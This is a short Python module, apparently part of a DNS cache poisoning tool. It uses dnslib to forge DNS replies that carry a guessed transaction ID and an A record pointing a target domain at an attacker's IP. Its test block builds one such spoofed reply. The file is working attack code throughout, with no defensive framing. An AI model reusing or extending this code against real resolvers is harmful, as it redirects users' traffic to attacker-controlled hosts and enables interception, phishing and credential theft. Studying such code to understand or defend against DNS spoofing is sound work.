from dnslib import DNSRecord, DNSQuestion, RR, QTYPE, A

from . import config


def parse_query(raw_packet): 
    """We use this to decode a DNS packet:"""
    return DNSRecord.parse(raw_packet)

def build_poison_reply(domain, txid, target_ip):
    """skeleton reply pattern, but this time set our own guessed TXID and  point the A record to our IP"""
    query = DNSRecord(q=DNSQuestion(domain))
    reply = query.reply()           
    reply.header.id = txid           
    reply.add_answer(RR(domain, QTYPE.A, rdata=A(target_ip), ttl=config.TTL))
    return reply.pack()

# Used for testing
if __name__ == "__main__":
    # poison reply on fixed txid
    pkt = build_poison_reply(config.TARGET_DOMAIN, 0x1337, config.ATTACKER_IP)
    print("forged poison reply:")
    print(DNSRecord.parse(pkt))